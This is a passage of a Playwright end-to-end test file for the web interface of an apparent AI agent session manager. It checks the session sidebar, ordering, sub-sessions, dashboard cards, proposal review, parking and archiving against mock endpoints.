    );
  };
  await show();
  await expect(sidebar.getByTestId('session-row').filter({ hasText: 'Fold the sidebar away' })).toBeVisible();
  // Picking a session folds it away again.
  await sidebar.locator('[data-testid="session-row"]:not([aria-current])').first().click();
  await expect(sidebar).toHaveCount(0);

  await show();
  await sidebar.getByRole('button', { name: 'Hide sessions' }).click();
  await expect(sidebar).toHaveCount(0);

  // On a wide screen it's open beside the page.
  await page.setViewportSize({ width: 1280, height: 800 });
  await expect(sidebar).toBeVisible();
});

test('a session that needs the user moves above the ones that do not, and drops back once it does not', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const older = 'Say something, the older session in the order';
  const newer = 'Say something, the newer session in the order';
  const olderId = await createSession(page, older);
  await finishTurn(page);
  await createSession(page, newer);
  await finishTurn(page);
  const rows = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row');
  // Where each is in the list, as the sessions of other tests come and go around them.
  const above = async (first: string, second: string) => {
    const texts = await rows.evaluateAll((nodes) => nodes.map((node) => node.textContent ?? ''));
    return texts.findIndex((text) => text.includes(first)) < texts.findIndex((text) => text.includes(second));
  };
  await expect.poll(() => above('the newer session', 'the older session')).toBe(true);

  // Something opens in the older one (nothing else happens in it): it goes above the newer one, without a reload.
  const highlight = await (await page.request.post(`/_mock/highlight?session=${olderId}&text=Look%20at%20this`)).json();
  await expect.poll(() => above('the older session', 'the newer session')).toBe(true);
  await expect(page.getByTestId('session-group').filter({ hasText: 'Waiting on you' })).toHaveCount(1);

  // The user has seen it: it drops back to where its last activity puts it.
  await page.request.post(`/api/v1/sessions/${olderId}/highlights/${highlight.id}/seen`, { data: {} });
  await expect.poll(() => above('the newer session', 'the older session')).toBe(true);
});

test('a folded working group can always be unfolded, even once no other group is left', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const phases = async () => {
    const sessions: { id: string; phase: string; parent_id?: string }[] = await (await page.request.get('/api/v1/sessions')).json();
    return sessions;
  };
  const setPhase = (id: string, phase: string) => page.request.post(`/_mock/phase?session=${id}&phase=${phase}`);
  const before = await phases();
  try {
    // Everything else parks, so only these are running; six at work and one idle make two groups.
    for (const session of before) await setPhase(session.id, 'parked');
    const ids: string[] = [];
    for (let i = 0; i < 7; i++) {
      const response = await page.request.post('/api/v1/sessions', { data: { prompt: `Start the tests in the background, number ${i} in a long list` } });
      ids.push((await response.json()).id);
    }
    await page.goto('/');
    // They finish their turns and sit idle (the background commands they started don't ask the user for anything).
    for (const id of ids) await expect.poll(async () => (await phases()).find((s) => s.id === id)?.phase).toBe('idle');
    for (const id of ids.slice(0, 6)) await setPhase(id, 'working');
    // The sidebar's list.
    const nav = page.getByTestId('sidebar').getByTestId('session-list');
    await expect(nav.getByTestId('session-group').filter({ hasText: 'Working (6)' })).toBeVisible();
    await nav.getByRole('button', { name: 'Fold' }).click();
    await expect(nav.getByTestId('session-row').filter({ hasText: 'in a long list' })).toHaveCount(1);

    // The last of the other group starts working: one group is left, and the way to unfold it is still there.
    await setPhase(ids[6], 'working');
    await expect(nav.getByRole('button', { name: 'Show' })).toBeVisible();
    await nav.getByRole('button', { name: 'Show' }).click();
    await expect(nav.getByTestId('session-row').filter({ hasText: 'in a long list' })).toHaveCount(7);
  } finally {
    for (const session of before) await setPhase(session.id, session.phase);
  }
});

test('sessions at work keep their places as they carry on', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const setPhase = (id: string, phase: string) => page.request.post(`/_mock/phase?session=${id}&phase=${phase}`);
  const activeAt = async (id: string) => {
    const sessions: { id: string; active_at: string }[] = await (await page.request.get('/api/v1/sessions')).json();
    return sessions.find((session) => session.id === id)?.active_at ?? '';
  };
  const olderId = await createSession(page, 'Keep at it, the older one at work');
  await finishTurn(page);
  const newerId = await createSession(page, 'Keep at it, the newer one at work');
  await finishTurn(page);
  try {
    await setPhase(olderId, 'working');
    await setPhase(newerId, 'working');
    const rows = page.getByTestId('sidebar').getByTestId('session-row');
    const above = async (first: string, second: string) => {
      const texts = await rows.evaluateAll((nodes) => nodes.map((node) => node.textContent ?? ''));
      return texts.findIndex((text) => text.includes(first)) < texts.findIndex((text) => text.includes(second));
    };
    await expect.poll(() => above('the newer one at work', 'the older one at work')).toBe(true);

    // The older one does something, so its last activity is the latest: it stays where it was.
    await page.request.post(`/_mock/say?session=${olderId}&text=Still%20going`);
    const olderActive = await activeAt(olderId);
    expect(Date.parse(olderActive)).toBeGreaterThan(Date.parse(await activeAt(newerId)));
    // As the open list hears of it, and after a reload.
    await expect(rows.filter({ hasText: 'the older one at work' }).locator('time').first()).toHaveAttribute('datetime', olderActive);
    expect(await above('the newer one at work', 'the older one at work')).toBe(true);
    await page.reload();
    await expect.poll(() => above('the newer one at work', 'the older one at work')).toBe(true);
  } finally {
    await setPhase(olderId, 'idle');
    await setPhase(newerId, 'idle');
  }
});

test('lists sub-sessions under their parent', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Fan out the work in sloppod');
  await finishTurn(page);
  const parent = page.url().split('/').pop();
  const response = await page.request.post(`/_mock/spawn?parent=${parent}&task=Fix%20the%20docs`);
  expect(response.ok()).toBe(true);

  await page.reload();
  const list = page.getByTestId('session-list');
  const parentRow = list.locator('li').filter({ has: page.getByTestId('sub-sessions') });
  await expect(parentRow.getByTestId('session-row').first()).toContainText('Fan out the work');
  await expect(parentRow.getByTestId('sub-sessions').getByTestId('session-row')).toContainText('Fix the docs');
  // A sub-session runs on the cheaper model unless the setting says otherwise.
  await expect(parentRow.getByTestId('sub-sessions').getByTestId('session-model')).toHaveText('sonnet');
  // Not listed a second time at the top level.
  await expect(list.getByTestId('session-row').filter({ hasText: 'Fix the docs' })).toHaveCount(1);
});

/** A session's card on the home page's dashboard, where it's waiting on the user or working. */
const sessionCard = (page: Page, id: string) =>
  page.getByTestId('dashboard').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);

test("a running session's card on the list page follows what it does, what waits on the user, and its turn ending", async ({ page, context }) => {
  const id = await createSession(page, 'Follow me from the list page');
  const list = await context.newPage();
  await list.goto('/');
  const card = sessionCard(list, id);
  const doing = card.getByTestId('session-doing-text');

  // The turn reads files on its way to asking to edit one, which waits on the user.
  await expect(card.getByTestId('session-waiting')).toHaveText('Waiting on you: 1 permission request');
  await expect(card.getByTestId('phase')).toHaveAttribute('data-phase', 'waiting');

  // Its tool calls as they come, retitled as the agent fills them in, then its message, gathered from its chunks and
  // shown as plain text.
  const update = (data: object) => list.request.post(`/_mock/update?session=${id}`, { data });
  await update({ sessionUpdate: 'tool_call', toolCallId: 'card-1', title: 'Run the tests', kind: 'execute', status: 'in_progress' });
  await expect(card.getByTestId('session-doing')).toHaveAttribute('data-kind', 'tool');
  await expect(doing).toHaveText('Run the tests');
  await update({ sessionUpdate: 'tool_call_update', toolCallId: 'card-1', title: 'cargo test -p sloppod-runtime' });
  await expect(doing).toHaveText('cargo test -p sloppod-runtime');
  // Another call's update doesn't take its place.
  await update({ sessionUpdate: 'tool_call_update', toolCallId: 'elsewhere', title: 'Something older' });
  await update({ sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: '**Half** way ' } });
  await update({ sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: 'there.' } });
  await expect(card.getByTestId('session-doing')).toHaveAttribute('data-kind', 'message');
  await expect(doing).toHaveText('Half way there.');

  // The turn ends: nothing waits on the user any more and it isn't working, so its card leaves the dashboard, and the
  // sidebar has it idle.
  await finishTurn(page);
  await expect(card).toHaveCount(0);
  const row = list.getByTestId('sidebar').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(row.getByTestId('phase')).toHaveAttribute('data-phase', 'idle');
});

test("a session's card says how many messages wait behind its turn, and the work item it's for", async ({ page }) => {
  const name = await workGraph(page, ['Cards for sessions']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const item = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.find(
    (i: { title: string }) => i.title === 'Cards for sessions',
  );
  const session = await (await page.request.post('/api/v1/sessions', { data: { prompt: 'Build the cards', work_item: item.id, grants: [] } })).json();
  await page.goto('/');
  const card = sessionCard(page, session.id);
  await expect(card.getByTestId('session-work-item')).toHaveText('Cards for sessions');

  // Its turn asks permission, and a message waits behind it.
  await expect(card.getByTestId('session-waiting')).toHaveText('Waiting on you: 1 permission request');
  await page.request.post(`/_mock/queue-image?session=${session.id}`);
  await expect(card.getByTestId('session-queued')).toHaveText('1 queued');

  // In the sidebar, rows stay short.
  await page.goto(`/sessions/${session.id}`);
  await page.setViewportSize({ width: 1400, height: 900 });
  const row = page.getByRole('navigation', { name: 'Sessions' }).locator(`[data-testid="session-row"][href="/sessions/${session.id}"]`);
  await expect(row).toBeVisible();
  await expect(row.getByTestId('session-work-item')).toHaveCount(0);
  await expect(row.getByTestId('session-doing')).toHaveCount(0);
});

test("a session's card shows the status its agent set, with its age, and its progress by its plan and its item's parts", async ({ page }) => {
  const name = await workGraph(page, ['Status on cards']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const item = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.find(
    (i: { title: string }) => i.title === 'Status on cards',
  );
  const parts = [];
  for (const title of ['The tool', 'The cards', 'The prompt']) {
    parts.push(await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title, parent_id: item.id } })).json());
  }
  await page.request.post(`/api/v1/work/items/${parts[0].id}/state`, { data: { state: 'done' } });
  const session = await (await page.request.post('/api/v1/sessions', { data: { prompt: 'Build the status line', work_item: item.id, grants: [] } })).json();
  await page.goto('/');
  const card = sessionCard(page, session.id);
  await expect(card.getByTestId('session-work-parts')).toHaveText('· 1/3 parts');
  await expect(card.getByTestId('session-status')).toHaveCount(0);

  // Its turn keeps a plan, one step of four done by the time it asks to edit a file.
  await expect(card.getByTestId('session-waiting')).toHaveText('Waiting on you: 1 permission request');
  await expect(card.getByTestId('session-plan-count')).toHaveText('1/4');
  await expect(card.getByTestId('session-plan-current')).toHaveText('Add exponential backoff');
  await expect(card.getByRole('progressbar', { name: 'Plan' })).toHaveAttribute('aria-valuenow', '1');
  await page.request.post(`/_mock/update?session=${session.id}`, {
    data: {
      sessionUpdate: 'plan',
      entries: [
        { content: 'Read', priority: 'medium', status: 'completed' },
        { content: 'Write', priority: 'medium', status: 'completed' },
        { content: 'Test', priority: 'medium', status: 'completed' },
        { content: 'Push', priority: 'medium', status: 'pending' },
      ],
    },
  });
  await expect(card.getByTestId('session-plan-count')).toHaveText('3/4');
  await expect(card.getByTestId('session-plan-current')).toHaveCount(0);

  // The agent says what it's working on; the card says how long ago, and the sidebar has the line too.
  const text = 'Adding the status column; migration done, wiring the API next';
  const at = new Date(Date.now() - 2 * 3600_000).toISOString();
  await page.request.post(`/_mock/status?session=${session.id}&text=${encodeURIComponent(text)}&at=${at}`);
  await expect(card.getByTestId('session-status-text')).toHaveText(text);
  await expect(card.getByTestId('session-status').locator('time')).toHaveText('2 hours ago');
  await page.goto(`/sessions/${session.id}`);
  await page.setViewportSize({ width: 1400, height: 900 });
  const row = page.getByRole('navigation', { name: 'Sessions' }).locator(`[data-testid="session-row"][href="/sessions/${session.id}"]`);
  await expect(row.getByTestId('session-status-text')).toHaveText(text);
  await expect(row.getByTestId('session-plan')).toHaveCount(0);

  // Declaring itself done, its summary takes the status's place.
  await page.goto('/');
  await page.request.post(`/_mock/finish?session=${session.id}&summary=Built the status line`);
  await expect(card.getByTestId('session-finish-summary')).toHaveText('Built the status line');
  await expect(card.getByTestId('session-status')).toHaveCount(0);
});

test('the list page folds sub-sessions under their parent into a line saying how they stand', async ({ page }) => {
  await createSession(page, 'Fan out the cards in sloppod');
  await finishTurn(page);
  const parent = page.url().split('/').pop()!;
  await rejectProposal(page, parent);
  const child = await (await page.request.post(`/_mock/spawn?parent=${parent}&task=Fix%20the%20card%20docs`)).json();

  await page.goto('/');
  const toggle = page.getByTestId('dashboard').locator('li').filter({ has: page.locator(`[data-testid="session-row"][href="/sessions/${parent}"]`) }).getByTestId('sub-sessions-toggle');
  await expect(toggle).toHaveAttribute('aria-expanded', 'false');
  await expect(sessionCard(page, child.id)).toHaveCount(0);
  await expect(toggle).toContainText(/^\s*1 sub-session\b/);
  // A question from the child shows on the line.
  await page.request.post(`/_mock/ask?session=${child.id}`);
  await expect(toggle).toContainText('1 waiting on you');
  await toggle.click();
  await expect(toggle).toHaveAttribute('aria-expanded', 'true');
  await expect(sessionCard(page, child.id)).toBeVisible();
});

/** A session for the dashboard's tests that's quiet once started: its turn starts commands in the background and ends. */
async function quietSession(page: Page, name: string): Promise<string> {
  const session = await (await page.request.post('/api/v1/sessions', { data: { prompt: `Start the tests in the background: ${name}` } })).json();
  await expect.poll(async () => (await (await page.request.get(`/api/v1/sessions/${session.id}`)).json()).phase).toBe('idle');
  return session.id;
}

const mockProposal = async (page: Page, data: object): Promise<Proposal> => (await page.request.post('/_mock/proposal', { data })).json();

/** The user's last visit ended this long ago. */
const lastVisit = (page: Page, ago: number) => page.request.post('/_mock/visit', { data: { last_visit: new Date(Date.now() - ago).toISOString() } });

test('the home page has the sidebar and a dashboard that counts from the last visit', async ({ page }) => {
  await lastVisit(page, 3 * 3600_000);
  await page.goto('/');
  await expect(page.getByTestId('sidebar')).toBeVisible();
  await expect(page.getByTestId('session-title')).toHaveText('Home');
  const since = page.getByTestId('dashboard-since');
  await expect(since.getByRole('heading')).toHaveText('Since you were last here');
  await expect(since.locator('time').first()).toHaveText('3 hours ago');
  // Coming back within the visit counts from the same time.
  await page.reload();
  await expect(since.locator('time').first()).toHaveText('3 hours ago');
  const seen = await (await page.request.post('/api/v1/me/seen', { data: {} })).json();
  expect(Date.parse(seen.last_visit)).toBeLessThan(Date.now() - 2 * 3600_000);
});

test.describe('the dashboard on a phone', () => {
  test.use({ viewport: { width: 390, height: 844 } });

  test('has the session list after it, and no sidebar', async ({ page }) => {
    await page.goto('/');
    await expect(page.getByTestId('dashboard')).toBeVisible();
    await expect(page.getByTestId('sidebar')).toHaveCount(0);
    await expect(page.getByTestId('all-sessions').getByTestId('session-list')).toBeVisible();
    await expect(page.getByRole('link', { name: 'New session' })).toBeVisible();
    const fits = await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth);
    expect(fits).toBe(true);
  });

  test("doesn't list the sessions the dashboard has as cards again", async ({ page }) => {
    await page.goto('/');
    const waiting = page.getByTestId('dashboard-waiting').getByTestId('session-row');
    await expect(waiting.first()).toBeVisible();
    const href = await waiting.first().getAttribute('href');
    await expect(page.getByTestId('all-sessions').getByTestId('session-row').first()).toBeVisible();
    await expect(page.getByTestId('all-sessions').locator(`[data-testid="session-row"][href="${href}"]`)).toHaveCount(0);
  });

  test('puts what marks a proposal above its text, and leaves its session to its card', async ({ page }) => {
    await lastVisit(page, 3600_000);
    const id = await quietSession(page, 'marks on a phone');
    await page.request.post(`/_mock/status?session=${id}&text=${encodeURIComponent('Up for review')}`);
    await page.request.post('/_mock/proposal', {
      data: {
        session: id,
        kind: 'github.pull_request.create',
        status: 'pending',
        payload: { repo: 'bo0tzz/sloppod', title: 'Marks', head: 'sloppod/marks', base: 'main', body: '' },
        review: { verdict: 'pass', summary: 'Sound, with a note about naming that runs on long enough to wrap.' },
      },
    });
    await page.goto('/');
    const item = page.getByTestId('dashboard-to-review').getByTestId('dashboard-proposal').filter({ hasText: 'Sound, with a note' });
    const verdict = await item.getByTestId('dashboard-verdict').boundingBox();
    const summary = await item.getByTestId('dashboard-review-summary').boundingBox();
    expect(summary!.y).toBeGreaterThan(verdict!.y + verdict!.height - 1);
    expect(summary!.width).toBeGreaterThan(250);
    await expect(item.getByTestId('dashboard-session')).toBeVisible();
    await expect(item.getByTestId('dashboard-summary')).toBeHidden();
  });
});

test("the dashboard lists what's to review in review order, with the review's verdict and the session's own words", async ({ page }) => {
  await lastVisit(page, 3600_000);
  const id = await quietSession(page, 'review order');
  await page.request.post(`/_mock/status?session=${id}&text=${encodeURIComponent('Three changes up; the top builds on the bottom')}`);
  const pr = (title: string, head: string, base: string) => ({
    session: id,
    kind: 'github.pr.create',
    status: 'pending',
    payload: { repo: 'bo0tzz/sloppod', head, base, title, body: '', draft: false },
  });
  // The top is proposed first, onto the bottom's branch.
  const top = await mockProposal(page, pr('Dash: the top', 'dash-top', 'dash-bottom'));
  const bottom = await mockProposal(page, { ...pr('Dash: the bottom', 'dash-bottom', 'main'), review: { verdict: 'pass', summary: 'The bottom is sound.' } });
  const layer = (title: string, head: string, base: string) => ({ head, base, head_sha: 'a1', title, body: '', draft: false });
  const stack = await mockProposal(page, {
    session: id,
    kind: 'github.stack.create',
    status: 'pending',
    payload: { repo: 'bo0tzz/sloppod', base: 'main', pull_requests: [layer('Dash: stack one', 'dash-s1', 'main'), layer('Dash: stack two', 'dash-s2', 'dash-s1')] },
  });

  await page.goto('/');
  const mine = page.getByTestId('dashboard-to-review').getByTestId('dashboard-proposal').filter({ has: page.locator(`[href="/sessions/${id}"]`) });
  await expect(mine).toHaveCount(3);
  await expect(mine.nth(0)).toHaveAttribute('data-id', bottom.id);
  await expect(mine.nth(1)).toHaveAttribute('data-id', top.id);
  await expect(mine.nth(2)).toHaveAttribute('data-id', stack.id);
  await expect(mine.nth(0).getByTestId('dashboard-verdict')).toHaveText('Review passed');
  await expect(mine.nth(0).getByTestId('dashboard-review-summary')).toHaveText('The bottom is sound.');
  await expect(mine.nth(1).getByTestId('dashboard-verdict')).toHaveCount(0);
  // A stack's pull requests, bottom up.
  await expect(mine.nth(2).getByTestId('dashboard-stack').locator('li')).toHaveText(['Dash: stack one', 'Dash: stack two']);
  await expect(mine.nth(0).getByTestId('dashboard-summary')).toHaveText('Three changes up; the top builds on the bottom');
  await expect(mine.nth(0)).toHaveAttribute('data-new', 'true');
  await expect(page.getByTestId('dashboard-since-review')).toContainText('new to review');
  // The session waits on the user for them.
  await expect(sessionCard(page, id).getByTestId('session-waiting')).toHaveText('Waiting on you: 3 proposals');

  // The review opens in place, and deciding one moves on to the next in order.
  await mine.nth(0).getByRole('button', { name: 'Review' }).click();
  await expect(page.getByRole('dialog')).toContainText('Dash: the bottom');
  await page.getByRole('button', { name: 'Reject…' }).click();
  await page.getByRole('button', { name: 'Reject', exact: true }).click();
  await expect(page.getByRole('dialog')).toContainText('Dash: the top');
  await page.keyboard.press('Escape');
  await expect(mine).toHaveCount(2);
});

test('the dashboard has the questions to answer, the failed proposals, and the sessions that failed since the last visit', async ({ page }) => {
  await lastVisit(page, 3600_000);
  const id = await quietSession(page, 'questions and failures');
  await page.request.post(`/_mock/status?session=${id}&text=${encodeURIComponent('Stuck on the token')}`);
  await page.request.post(`/_mock/ask?session=${id}`);
  await mockProposal(page, {
    session: id,
    kind: 'github.issue.create',
    status: 'failed',
    error: 'Dash: the token expired',
    payload: { repo: 'bo0tzz/sloppod', issues: [{ title: 'Dash: an issue', body: '', labels: [] }] },
  });
  for (let i = 0; i < 2; i++) await page.request.post(`/_mock/failure?session=${id}&title=${encodeURIComponent('The turn failed')}&description=overloaded`);

  await page.goto('/');
  const ofSession = { has: page.locator(`[href="/sessions/${id}"]`) };
  const question = page.getByTestId('dashboard-question').filter(ofSession);
  await expect(question).toContainText('Which backoff strategy should reconnects use?');
  await expect(question).toHaveAttribute('data-new', 'true');
  await expect(question.getByTestId('dashboard-summary')).toHaveText('Stuck on the token');
  await expect(page.getByTestId('dashboard-since-answer')).toContainText('new to answer');
  await expect(sessionCard(page, id).getByTestId('session-waiting')).toHaveText('Waiting on you: 1 question');

  const failed = page.getByTestId('dashboard-failed-proposals').getByTestId('dashboard-proposal').filter(ofSession);
  await expect(failed.getByTestId('proposal-error')).toHaveText('Dash: the token expired');

  const failure = page.getByTestId('dashboard-failures').getByTestId('dashboard-failure').filter(ofSession);
  await expect(failure.getByTestId('dashboard-failure-text')).toHaveText('The turn failed: overloaded (2 times)');
  await expect(failure.getByTestId('dashboard-summary')).toHaveText('Stuck on the token');

  // Another failure counts too, and the latest is the one shown.
  await page.request.post(`/_mock/failure?session=${id}`);
  await page.reload();
  await expect(page.getByTestId('dashboard-failures').getByTestId('dashboard-failure').filter(ofSession).getByTestId('dashboard-failure-text')).toHaveText(
    'The turn failed (3 times)',
  );
});

test("the dashboard's running section has the working sessions and the proposals in review", async ({ page }) => {
  const id = await quietSession(page, 'running');
  await mockProposal(page, {
    session: id,
    kind: 'github.pr.create',
    status: 'in_review',
    payload: { repo: 'bo0tzz/sloppod', head: 'dash-review', base: 'main', title: 'Dash: in review', body: '', draft: false },
    review: { round: 1 },
  });
  await page.request.post(`/_mock/phase?session=${id}&phase=working`);
  try {
    await page.goto('/');
    const running = page.getByTestId('dashboard-running-section');
    await expect(running.getByTestId('dashboard-running').locator(`[data-testid="session-row"][href="/sessions/${id}"]`)).toBeVisible();
    const review = running.getByTestId('dashboard-in-review').getByTestId('dashboard-proposal').filter({ hasText: 'Dash: in review' });
    await expect(review).toContainText('in review, round 1');

    // Idle, it isn't running any more.
    await page.request.post(`/_mock/phase?session=${id}&phase=idle`);
    await expect(running.getByTestId('dashboard-running').locator(`[href="/sessions/${id}"]`)).toHaveCount(0);
  } finally {
    await page.request.post(`/_mock/phase?session=${id}&phase=idle`);
  }
});

test('since the last visit, the dashboard has the items handed back unfinished, and what was done', async ({ page }) => {
  await lastVisit(page, 3600_000);
  const name = await workGraph(page, ['Dash: carry on', 'Dash: finished item']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const items: { id: string; title: string }[] = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items;
  const item = (title: string) => items.find((i) => i.title === title)!.id;
  const session = await (
    await page.request.post('/api/v1/sessions', { data: { prompt: 'Start the tests in the background: dash unfinished', work_item: item('Dash: carry on'), grants: [] } })
  ).json();
  await expect.poll(async () => (await (await page.request.get(`/api/v1/sessions/${session.id}`)).json()).phase).toBe('idle');
  await page.request.post(`/_mock/finish?session=${session.id}&summary=${encodeURIComponent('The API is in; the UI waits on you')}`);
  await page.request.post('/_mock/wrap-up', { data: { item: item('Dash: carry on'), session: session.id, note: 'Dash: the API is done; the UI is left' } });
  await page.request.post(`/api/v1/work/items/${item('Dash: finished item')}/state`, { data: { state: 'done' } });
  const id = await quietSession(page, 'done');
  await mockProposal(page, {
    session: id,
    kind: 'github.pr.create',
    status: 'executed',
    payload: { repo: 'bo0tzz/sloppod', head: 'dash-merged', base: 'main', title: 'Dash: merged change', body: '', draft: false },
    result: { url: 'https://github.com/bo0tzz/sloppod/pull/4242', number: 4242 },
  });
  await page.request.post('/_mock/pull?repo=bo0tzz/sloppod&number=4242&state=merged');

  await page.goto('/');
  const unfinished = page.getByTestId('dashboard-unfinished-item').filter({ hasText: 'Dash: carry on' });
  await expect(unfinished.getByTestId('dashboard-unfinished-note')).toHaveText('Dash: the API is done; the UI is left');
  await expect(unfinished.getByTestId('dashboard-summary')).toHaveText('The API is in; the UI waits on you');
  await expect(unfinished.getByRole('link', { name: 'Dash: carry on' })).toHaveAttribute('href', `/work/${graph}?item=${encodeURIComponent(item('Dash: carry on'))}`);

  const done = page.getByTestId('dashboard-done');
  await expect(done.locator('[data-kind="merged"]').filter({ hasText: 'Dash: merged change' })).toContainText('bo0tzz/sloppod#4242');
  await expect(done.locator('[data-kind="proposal"]').filter({ hasText: 'Dash: merged change' })).toBeVisible();
  await expect(done.locator('[data-kind="item"]').filter({ hasText: 'Dash: finished item' })).toBeVisible();
  // The session that declared itself done, with what it said.
  await expect(done.locator('[data-kind="session"]').filter({ has: page.locator(`[href="/sessions/${session.id}"]`) }).getByTestId('dashboard-summary')).toHaveText(
    'The API is in; the UI waits on you',
  );

  // Counted from a later visit, none of it is new.
  await lastVisit(page, 0);
  await page.reload();
  await expect(page.getByTestId('dashboard-unfinished-item').filter({ hasText: 'Dash: carry on' })).toHaveCount(0);
  await expect(done.locator('[data-kind="merged"]').filter({ hasText: 'Dash: merged change' })).toHaveCount(0);
});

test('deleting a session deletes its sub-sessions, also below one already deleted', async ({ page }) => {
  await createSession(page, 'Root of a tree in sloppod');
  const a = page.url().split('/').pop();
  const spawn = async (parent: string | undefined, task: string) =>
    (await (await page.request.post(`/_mock/spawn?parent=${parent}&task=${task}`)).json()).id as string;
  const b = await spawn(a, 'Middle');
  const c = await spawn(b, 'Leaf');
  expect((await page.request.delete(`/api/v1/sessions/${b}`)).ok()).toBe(true);
  expect((await page.request.post(`/api/v1/sessions/${c}/restore`)).ok()).toBe(true);
  expect((await page.request.delete(`/api/v1/sessions/${a}`)).ok()).toBe(true);
  const deleted = (await (await page.request.get('/api/v1/sessions/deleted')).json()) as { id: string }[];
  expect(deleted.map((s) => s.id)).toEqual(expect.arrayContaining([a, b, c]));
});

test('a message from another session shows folded under its summary', async ({ page }) => {
  await createSession(page, 'Wait for a report');
  await finishTurn(page);
  const summary = `Sub-session "Docs" reports it's done`;
  const text = `sloppod: your sub-session "Docs" reports that it's done: Rewrote the deploy guide.`;
  await page.request.post(
    `/_mock/notice?text=${encodeURIComponent(text)}&summary=${encodeURIComponent(summary)}`,
  );
  const notice = page.getByTestId('system-notice').filter({ hasText: summary });
  await expect(notice).toBeVisible();
  await expect(notice.getByText('Rewrote the deploy guide.')).toBeHidden();
  await notice.getByText(summary).click();
  await expect(notice.getByText('Rewrote the deploy guide.')).toBeVisible();
});

test('parks a session and wakes it by sending a message', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Park me in sloppod');
  await finishTurn(page);
  // One that waits on the user is listed with the running ones, parked or not.
  await rejectProposal(page, id);

  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  const parked = page.getByTestId('parked-sessions');
  await expect(parked.getByTestId('session-row').filter({ hasText: 'Park me' })).toBeVisible();
  await expect(page.getByTestId('session-list').getByTestId('session-row').filter({ hasText: 'Park me' })).toHaveCount(0);

  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Carry on');
  await box.press('Enter');
  await expect(phase(page)).not.toHaveAttribute('data-phase', 'parked');
  // Other tests' sessions may be parked meanwhile: this one isn't any more.
  await expect(parked.getByTestId('session-row').filter({ hasText: 'Park me' })).toHaveCount(0);
});

test('a reply read just as the session parks stays read, whichever of the two the page hears of first', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Read me as you park me in sloppod');
  await finishTurn(page);
  // The read report goes out only once parking is answered, and that answer reaches the page only after the read's
  // push: it was sent before the read moved, with the same `updated_at`.
  let parkAnswered!: () => void;
  const parking = new Promise<void>((resolve) => (parkAnswered = resolve));
  await page.route(`**/api/v1/sessions/${id}/read`, async (route) => {
    await parking;
    await route.continue();
  });
  await rejectProposal(page, id);
  let parked!: () => void;
  const answered = new Promise<void>((resolve) => (parked = resolve));
  await page.route(`**/api/v1/sessions/${id}/park`, async (route) => {
    const response = await route.fetch();
    parkAnswered();
    await readReply(page, id);
    await page.waitForTimeout(300);
    await route.fulfill({ response });
    parked();
  });
  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await answered;
  await expect(page.getByTestId('parked-sessions').getByTestId('session-row').filter({ hasText: 'Read me as you park me' })).toBeVisible();
  await expect(page.getByTestId('session-list').getByTestId('session-row').filter({ hasText: 'Read me as you park me' })).toHaveCount(0);
});

test('an archived session is read-only, listed apart, and resumed from its menu or the banner', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Archive me in sloppod');
  await finishTurn(page);
  await rejectProposal(page, id);
  // Read, or it would stay listed with the running ones once parked, and its row move under the menu once read.
  await readReply(page, id);
  const row = page.locator(`[data-testid="session-row"][href="/sessions/${id}"]`);

  // Parked with work not pushed, it says so, and archiving it by hand warns that the work goes.
  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  await page.request.post(`/_mock/checkouts?session=${id}&unpushed=2`);
  await expect(row.getByTestId('session-unpushed')).toBeVisible();
  await row.click({ button: 'right' });
  await page.getByRole('menuitem', { name: 'Archive…' }).click();
  const dialog = page.getByRole('dialog');
  await expect(dialog).toContainText("work that isn't pushed, in repo");
  await dialog.getByRole('button', { name: 'Archive' }).click();

  // Archived: no composer, a banner to resume it, and listed under Archived, which unfolds for the open session.
  await expect(page.getByTestId('archived')).toBeVisible();
  await expect(page.getByRole('textbox', { name: 'Prompt' })).toHaveCount(0);
  await expect(phase(page)).toHaveText('Archived');
  const archived = page.getByTestId('archived-sessions');
  await expect(archived.locator(`[href="/sessions/${id}"]`)).toBeVisible();
  await expect(page.getByTestId('parked-sessions').locator(`[href="/sessions/${id}"]`)).toHaveCount(0);
  await expect(row.getByTestId('session-unpushed')).toHaveCount(0);

  await row.click({ button: 'right' });
  await expect(page.getByRole('menuitem', { name: 'Wake' })).toHaveCount(0);
  await expect(page.getByRole('menuitem', { name: 'Archive…' })).toHaveCount(0);
  await page.getByRole('menuitem', { name: 'Resume' }).click();
  await expect(phase(page)).not.toHaveAttribute('data-phase', 'parked');
  await expect(page.getByTestId('archived')).toHaveCount(0);
  await expect(page.getByRole('textbox', { name: 'Prompt' })).toBeVisible();
  await expect(archived).toHaveCount(0);

  // Archived again, the banner's button resumes it too.
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await page.getByRole('button', { name: 'Session actions' }).click();
